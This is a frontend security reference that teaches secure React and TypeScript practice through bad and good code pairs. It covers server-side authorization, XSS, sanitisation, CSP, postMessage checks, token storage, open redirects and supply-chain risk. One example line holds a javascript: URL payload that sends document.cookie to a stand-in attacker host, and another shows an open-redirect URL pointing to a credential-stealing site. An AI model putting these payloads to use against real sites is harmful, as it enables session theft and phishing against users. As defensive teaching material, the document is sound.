# Frontend Security

The client is not a security boundary. It is a display surface and a convenience layer that ships to a hostile environment. This document covers what security actually means on the client: what the browser can and cannot be trusted with, where untrusted data reaches the DOM, and the controls that belong on the client side of the line.

Reference: https://owasp.org/www-project-top-ten/ · https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP

## 1. The client is never the security boundary

> **Frontend validation and UI visibility are never authorization.** Every sensitive operation is authorized on the server, on every request, based on server-held state.

`RULEBOOK/SECURITY.md` §3.1 is the authority; this section is its client-side implementation.

Three facts make everything else follow:

1. **The client is a text file the attacker has.** View source, edit JS in DevTools, replay the request with modified parameters. Nothing you ship is hidden.
2. **The browser is attacker-controlled.** Any value in the DOM, `localStorage`, a cookie, a header, or a `postMessage` can be written by the person operating the browser.
3. **Client-side checks are UX, not enforcement.** Disable the button for the user's benefit; authorize the request for the system's.

```tsx
// Bad: authorization decided by the client. The user edits `isAdmin` in the console
// and the button reappears — and the server never checked.
if (user.role === "admin") {
  return <DeleteWorkspaceButton workspaceId={workspace.id} />;
}
```

```ts
// The client may render the shortcut. The server enforces it, per object.
// server/routes/workspace.ts
app.delete("/workspaces/:id", requireAuth, async (req, res) => {
  const membership = await db.memberships.findFirst({
    where: { workspaceId: req.params.id, userId: req.user.id, role: "admin" },
  });
  if (!membership) return res.sendStatus(404);      // not "found for this user"
  await db.workspaces.delete({ where: { id: req.params.id } });
  res.sendStatus(204);
});
```

Rules that follow, all citing `RULEBOOK/SECURITY.md`:

- **Authorize every request server-side, per operation, per object** (§3.2). Route-level checks do not cover IDOR: "can this user hit the endpoint" is not "can this user read *this record*."
- **Deny by default** — a new endpoint is closed until explicitly granted.
- **Decide from server-held state only** — never from a claim, header, or field the client can set.
- **Test the negative path** with a real unauthorized request and confirm 403/404, not that the authorized case works.
- **Middleware is not authorization** — it matches paths, not objects, and does not run for every cached response (`nextjs.md` §8).

## 2. XSS: stored, reflected, DOM

Cross-site scripting is untrusted data executing as script in your origin. The three delivery routes:

| Type | Mechanism |
|---|---|
| **Stored** | The payload is persisted (a comment, a profile name, a filename) and rendered to every user |
| **Reflected** | The payload is echoed in the response from a URL parameter |
| **DOM-based** | The payload never reaches the server; client-side code writes it into the DOM (`innerHTML`, `location` into an attribute, `document.write`) |

All three have the same consequence: script running in your origin, with access to your session, your `localStorage`, and every request your users make.

**What React's escaping actually covers.** React escapes text content rendered through JSX:

```tsx
// Safe: React escapes this. It renders as text, not as markup.
<p>{userComment}</p>
```

That protection is exactly as wide as JSX text interpolation. It does **not** cover:

- `dangerouslySetInnerHTML` (§3)
- attributes that accept URLs: `href`, `src`, `formAction`, `xlink:href` — `javascript:` and `data:text/html` schemes are not escaped, because they are not HTML entities
- event-handler attributes written by other means
- template literals written into the DOM by non-React code (`innerHTML` in a plain `useEffect`)
- strings passed to `eval` (§4)

```tsx
// Bad: React escapes the value as text, but the attribute is a URL, and the
// scheme is not an entity the browser will refuse.
<a href={userSubmittedUrl}>profile</a>
// userSubmittedUrl = "javascript:fetch('//evil.example?c='+document.cookie)"

// Good: validate the URL before it becomes an href
function safeHref(raw: string): string | undefined {
  try {
    const url = new URL(raw, window.location.origin);
    return ["http:", "https:", "mailto:"].includes(url.protocol) ? url.href : undefined;
  } catch {
    return undefined;
  }
}
<a href={safeHref(userSubmittedUrl)}>profile</a>
```

The rule generalises: **encode for the output context, and a URL attribute is a different context from text content** (`RULEBOOK/SECURITY.md` §5).

## 3. Rich HTML and `dangerouslySetInnerHTML`

`dangerouslySetInnerHTML` bypasses React's escaping entirely. It is a deliberate escape hatch with a warning in its name, and it requires three things: sanitisation with a vetted library, a comment justifying the need, and server-side re-validation of anything that came from a user.

```tsx
// Bad: raw user-supplied content into the DOM. This is stored XSS with one step.
<div dangerouslySetInnerHTML={{ __html: comment.body }} />

// Good: sanitised, and the justification is written down
import DOMPurify from "dompurify";

export function RichComment({ body }: { body: string }) {
  // Sanitised because this is the only place in the app that renders third-party
  // rich text; all tags are stripped except the allowlisted subset below.
  const clean = DOMPurify.sanitize(body, {
    ALLOWED_TAGS: ["p", "strong", "em", "a", "ul", "ol", "li"],
    ALLOWED_ATTR: ["href"],
  });
  return <div dangerouslySetInnerHTML={{ __html: clean }} />;
}
```

Sanitisation rules:

- **Use a library, not a regex.** HTML is not parseable by regular expression; every regex sanitiser has a bypass.
- **Sanitise on the server too**, or sanitise server-side only. A sanitiser running in the browser can be bypassed by modifying the client — sanitising only on the client is a decorative control.
- **An allowlist, always.** Stripping `script` tags while permitting arbitrary attributes and `style` permits `onerror` handlers and CSS-based data exfiltration (`RULEBOOK/SECURITY.md` §4 — allowlist, not blocklist).
- **Strip `href` schemes** — `javascript:` and `data:` survive most naive allowlists.
- **Prefer Markdown rendered to React elements.** The parser produces elements, not an HTML string, and the escaping is React's.
- **Never sanitise and then trust the result for a second render path** — one sanitiser, one place, one output format.

If the content is your own static HTML, ship it as a build-time constant rather than user data. The moment it can be edited by a user, it is untrusted input.

## 4. No dynamic code execution

```tsx
// Every one of these is remote code execution with a friendlier name
eval(userInput);
new Function(userInput)();
setTimeout(userInput);            // string form, not a function
element.setAttribute("onclick", userInput);
```

There is no safe version, no sanitisation, and no legitimate frontend use. A calculator "feature" that `eval`s an expression, a template engine that compiles user input, a "JSONP-style" script injection — all of it is `eval` with a cover story (`RULEBOOK/SECURITY.md` §5, prohibited behaviour 3 and 8).

Legitimate alternatives:

| Need | Instead |
|---|---|
| Evaluate a restricted expression | A parser library with an explicit grammar, or `new Function` at build time on a **static** string only |
| Deserialise data | `JSON.parse` with schema validation |
| Inject behaviour | A named function, dispatched from a closed set |

## 5. CSP-relevant decisions

Content Security Policy is the control that limits what an injected script can do — and it is a **set of decisions you make in code**, not a header appended at the end.

| Decision | Effect on CSP |
|---|---|
| Inline `<script>` blocks | Requires `unsafe-inline` — which defeats most of the value |
| Inline `style="..."` attributes and `<style>` blocks | Requires `unsafe-inline` for `style-src` |
| `eval`/`new Function` | Requires `unsafe-eval` — so §4 is a CSP decision too |
| Third-party domains | Each must be allowlisted in `script-src`, `img-src`, `connect-src`, `font-src` |
| `postMessage` origins | Not a CSP concern, but the same allowlist discipline (§6) |
| Nonces/hashes on inline scripts | The strict path: a per-response nonce, only if the framework emits it |

Write the frontend so the policy can be strict:

- **No inline scripts, no inline styles, no `eval`** — then `default-src 'self'` plus short domain lists is possible.
- **One animation/analytics/consent domain is a CSP entry.** Fewer dependencies, shorter policy.
- **`strict-dynamic`** is the correct companion for a bundled app, where script URLs are hashed and inline handlers are unnecessary.

The header itself is a server concern (`skills/devops-infrastructure/references/infrastructure-security.md`); the decisions that make it achievable are made here.

## 6. `postMessage` and origin checks

```ts
// Bad: accepts a message from anyone, and trusts its content
window.addEventListener("message", (event) => {
  if (event.data.type === "resize") applyLayout(event.data.height);
});
```

```ts
// Good: verify the origin, verify the shape, and reject everything else
const TRUSTED_EMBED_ORIGIN = "https://embed.trusted-partner.example";

window.addEventListener("message", (event: MessageEvent) => {
  if (event.origin !== TRUSTED_EMBED_ORIGIN) return;   // 1. who sent this
  if (event.source !== embedRef.current?.contentWindow) return;  // 2. from whom exactly
  const data = event.data;
  if (typeof data !== "object" || data === null || data.type !== "resize") return;  // 3. shape
  if (typeof data.height !== "number" || !Number.isFinite(data.height)) return;
  applyLayout(Math.min(data.height, 20_000));           // 4. bounded
});
```

`event.origin` is the browser's statement about where the message came from; `event.source` is *which window*. Checking `event.origin` alone permits any window on that origin, which for a multi-tenant embed origin is a real hole. Validate both, then validate the payload shape, then bound it — an injected `<iframe>` on a trusted origin is exactly the attack this order defeats.

**Never send secrets over `postMessage`.** Every window that can reach you can read what you post, and `targetOrigin` must be an exact origin — never `"*"` (`RULEBOOK/SECURITY.md` §7).

## 7. Third-party script risk

Every third-party script runs **in your origin**: it reads your DOM, your cookies, your `localStorage`, and every request your page makes. That is worse than a backend breach, because it is invisible to your server logs.

| Risk | Control |
|---|---|
| Reading session tokens out of `localStorage` | Do not put session tokens in `localStorage` (§8) |
| Modifying the DOM or intercepting form submits | Subresource Integrity where possible; `CSP` domain allowlists; host critical assets yourself |
| Becoming a different script without a deploy | Pin versions; review upgrades (`RULEBOOK/SECURITY.md` §13) |
| Tag managers enabling arbitrary injection by a marketer | Decide who may inject script into your origin, in writing. This is a security decision disguised as a convenience |
| Changing APIs under you | Version-locked SDKs, and a contract test for anything you depend on |

A tag manager that lets a non-engineer add arbitrary JavaScript grants script execution in your origin to that person's credentials. Decide that deliberately, or forbid it.

## 8. Token storage: `localStorage` versus cookies

This is the XSS-versus-CSRF trade, and both sides must be decided rather than defaulted into.

| | `localStorage` / `sessionStorage` | `Cookie` |
|---|---|---|
| Readable by JS | **Yes** — any XSS exfiltrates it immediately | **No**, with `HttpOnly` |
| Survives XSS | No — the token is gone with one injected script | Yes, but the script cannot read it |
| CSRF exposure | None (not sent automatically) | Mitigated by `SameSite=Lax`/`Strict` plus origin checks |
| Sent automatically | No | Yes |
| Logged in URLs, referrers | No (unless you put it there) | Not in a URL unless you put it there |

Rules:

- **Never store an access token or session identifier in `localStorage`.** One stored-XSS bug becomes full account takeover, and the XSS may be in a third-party script (§7), not in your code. `RULEBOOK/SECURITY.md` §6 — cookie flags `HttpOnly; Secure; SameSite=Lax` set deliberately.
- **`sessionStorage` shares the exposure** and adds tab-scoped lifetime. It is not a mitigation.
- **Non-sensitive preferences** (theme, sidebar state, dismissed banners) are fine in `localStorage`. They are not credentials.
- **CSRF is not solved by moving the token to `localStorage`.** Server Actions and mutations need `SameSite` cookies or an anti-CSRF token regardless (`RULEBOOK/SECURITY.md` §5, §6).
- **Never put a token in a URL** — query strings land in server logs, referrer headers, browser history, and analytics.
- **If you must hold a short-lived credential client-side**, treat it as already compromised: short expiry, minimal scope, a revocation path, and no refresh token anywhere near the client.

## 9. Open redirects in client routing

An open redirect takes a user who clicked a trusted link to an attacker's page. It feeds phishing, and it poisons the trust the user just expressed.

```tsx
// Bad: any URL the user supplies becomes a redirect target
router.push(searchParams.get("next") ?? "/");
// ?next=https://login.example-stealer.co/login
```

```ts
// Good: only internal paths, and the check is a function, not an inline read
export function safeRedirect(
  raw: string | null | undefined,
  fallback = "/dashboard"
): string {
  if (!raw) return fallback;
  // Must be a path-absolute reference. Reject anything with a scheme or authority.
  if (!raw.startsWith("/") || raw.startsWith("//")) return fallback;
  try {
    const { pathname, search } = new URL(raw, window.location.origin);
    return pathname + search;
  } catch {
    return fallback;
  }
}

router.replace(safeRedirect(searchParams.get("next")));
```

The failure is the `//host` form and any absolute URL — both resolve outside your origin. The same validation belongs on the server's redirect response, since the client is not a boundary (§1).

## 10. Client-side authorization is theatre

Enumerate the client behaviours that are commonly mistaken for security controls, so they can be named in review:

| "Control" | What it actually is |
|---|---|
| Hiding a nav link or button | UI cleanliness |
| `disabled` on a submit button | Bandwidth and duplicate-submission prevention |
| A route guard in the client router | UX |
| Role checks in a client-side `if` | UX |
| Validating a form before submit | UX and bandwidth |
| Reading a role from a decoded JWT in `localStorage` | UX — and a token the attacker also holds |
| Client-side feature flags gating an admin action | UX |
| Obfuscated or minified business logic | Nothing |

Each of them is worth doing for the user. None of them is a control. The server must re-decide every one of them (`RULEBOOK/SECURITY.md` §3.1, §3.2, prohibited behaviour 1).

## 11. Injection at the client boundary

The client builds strings that become requests, URLs, and storage keys. Untrusted input reaching those strings is injection even when no SQL is involved.

| Boundary | Rule |
|---|---|
| **Query strings** | `URLSearchParams` / `new URL()` — never string concatenation. It handles encoding, and it cannot produce a malformed parameter |
| **Request bodies** | `JSON.stringify` of an object. Never a template literal of JSON |
| **Path segments** | `encodeURIComponent` on every user-supplied segment |
| **Storage keys** | A closed set or a namespaced prefix. `localStorage[userId + ":" + key]` from a raw `userId` is a key collision attack |
| **Log lines** | Strip newlines from untrusted values before logging (`RULEBOOK/SECURITY.md` §5, log injection) |
| **Error messages** | Never return internal detail to the client — no stack trace, no SQL, no internal identifier (§17) |

```ts
// Bad: concatenated query string — one percent-encoded or malformed value breaks it
fetch(`/api/invoices?status=${status}&sort=${sort}`);

// Good: encoded by construction
const params = new URLSearchParams({ status, sort });
fetch(`/api/invoices?${params}`);
```

**`JSON.parse` output is a boundary** and is validated with a schema, not cast (`RULEBOOK/SECURITY.md` §4; `typescript.md` §5.2 covers the typing).

## 12. Disabling DevTools is theatre

```ts
// Not a control. Bypassed in the console in three seconds, and it annoys the
// legitimate users — including the ones debugging your bug report.
document.addEventListener("contextmenu", (e) => e.preventDefault());
document.addEventListener("keydown", (e) => {
  if (e.key === "F12" || (e.ctrlKey && e.shiftKey && e.key === "I")) e.preventDefault();
});
```

This detects a keypress. It does not prevent the DevTools menu item, the browser menu, a separate window, `--auto-open-devtools-for-tabs`, a remote debugging session, or a proxy. It provides no protection, breaks assistive-technology shortcuts, and signals to a reviewer that security was performed rather than implemented.

Protect the data on the server, or accept that the data is public.

## 13. Dependency and supply-chain surface

The client bundle is supply chain in the most literal sense: every dependency is code you ship to every user.

- **A new dependency is a permanent security commitment** (`RULEBOOK/SECURITY.md` §13). Check for known vulnerabilities, then check maintenance and the maintainer count, then check what it transitively pulls.
- **Audit the bundle.** `npm audit` finds known CVEs; it does not find a malicious package released last week. Read what an upgrade actually changes before adopting it.
- **Pin and lock.** Committed lockfile, no floating ranges in production dependencies.
- **Watch install scripts.** A `postinstall` hook runs on your machine with your credentials — that is a build-time attack surface, not a runtime one (`skills/devops-infrastructure`).
- **Typosquatting is real.** `lodahs`, `reqeusts`. Read the name, verify the registry source, verify the integrity hash.
- **No dependency introduced for convenience** (`RULEBOOK/CODE-QUALITY.md` §6). A "tiny" date formatter is a permanent commitment in exchange for one function.
- **Own your critical paths.** Authentication UI, payment forms, and session handling should not depend on a package you do not control.

## 14. Review checklist

- [ ] No authorization decision, no validation decision, and no "hidden" data exists only on the client (`RULEBOOK/SECURITY.md` §3.1).
- [ ] Every sensitive operation is authorized server-side per request per object, deny by default, negative path tested.
- [ ] No user-supplied string reaches the DOM other than as escaped JSX text.
- [ ] `dangerouslySetInnerHTML` is sanitised by a library with an allowlist, on the server, with a justification comment.
- [ ] URL attributes (`href`, `src`, `formAction`) are scheme-validated.
- [ ] No `eval`, `new Function`, string `setTimeout`, or dynamically constructed handlers.
- [ ] The code is written such that a strict CSP is achievable: no inline script, no inline style, no `eval`.
- [ ] `postMessage` handlers verify `origin`, `source`, payload shape, and bounds; nothing secret is posted.
- [ ] Third-party scripts are inventoried, version-pinned, and reviewed for what they can read in the origin.
- [ ] No access token, refresh token, or session identifier in `localStorage` or `sessionStorage`.
- [ ] Redirect targets are path-relative only; absolute and `//host` forms are rejected.
- [ ] No token or secret in any URL.
- [ ] Boundaries are encoded with `URLSearchParams` / `JSON.stringify` / `encodeURIComponent`, never concatenated.
- [ ] No DevTools-blocking or context-menu-blocking code claims to be a control.
- [ ] New dependencies were vulnerability-checked, maintenance-checked, and justified.

## 15. Related documents

| Document | Relationship |
|---|---|
| `RULEBOOK/SECURITY.md` | §3.1 and §3.2 the absolute rule, §4 validation, §5 output encoding, §6 sessions, §10 API security, §13 supply chain, §17 prohibited behaviours — the authority this file implements |
| `RULEBOOK/CODE-QUALITY.md` | §3 type safety and honest contracts; §6 dependency discipline |
| `skills/frontend/references/nextjs.md` | §4 route handlers and server actions as public endpoints; §8 middleware is not authorization |
| `skills/frontend/references/typescript.md` | §5 typing route handler input as `unknown` then parsing; §7 DTO boundary |
| `skills/frontend/references/state-management.md` | §3.1 — server state in the client is a second source of truth and a second exposure |
| `skills/design/references/anti-patterns.md` | Dark patterns — UX manipulation is a different failure, in the same family |
| `skills/devops-infrastructure/references/infrastructure-security.md` | The CSP header, deployment origin, and supply-chain controls |
| `skills/backend/references/authentication.md`, `authorization.md` | Where the real controls live |

## 16. Failure modes

- A `disabled` button described as access control in the handoff.
- A client route guard that "protects" `/admin` while the API behind it authorises nothing.
- `dangerouslySetInnerHTML` with un-sanitised user content, or with a regex "sanitiser" that has a bypass.
- `href={userUrl}` where the value can be `javascript:` — React escaped it as attribute text, which does not stop a scheme.
- A `postMessage` handler that checks nothing, accepts every origin, and applies the payload's dimensions.
- `localStorage.setItem("token", ...)` turning one XSS — possibly from a third-party tag — into full account takeover.
- An open redirect from `?next=` where the value is any absolute URL.
- `eval` in an "expression evaluator" or template-compiler feature.
- A tag manager that lets anyone publish arbitrary script into the production origin.
- A `console.log` of a full response body containing tokens, described as debugging.
- `npm install` of a convenience package with an install script and no vulnerability check.
- DevTools-blocked and context-menu-blocked, reported as a hardening measure.
- A security review that verifies the authorized path only, and never fires the unauthorized request.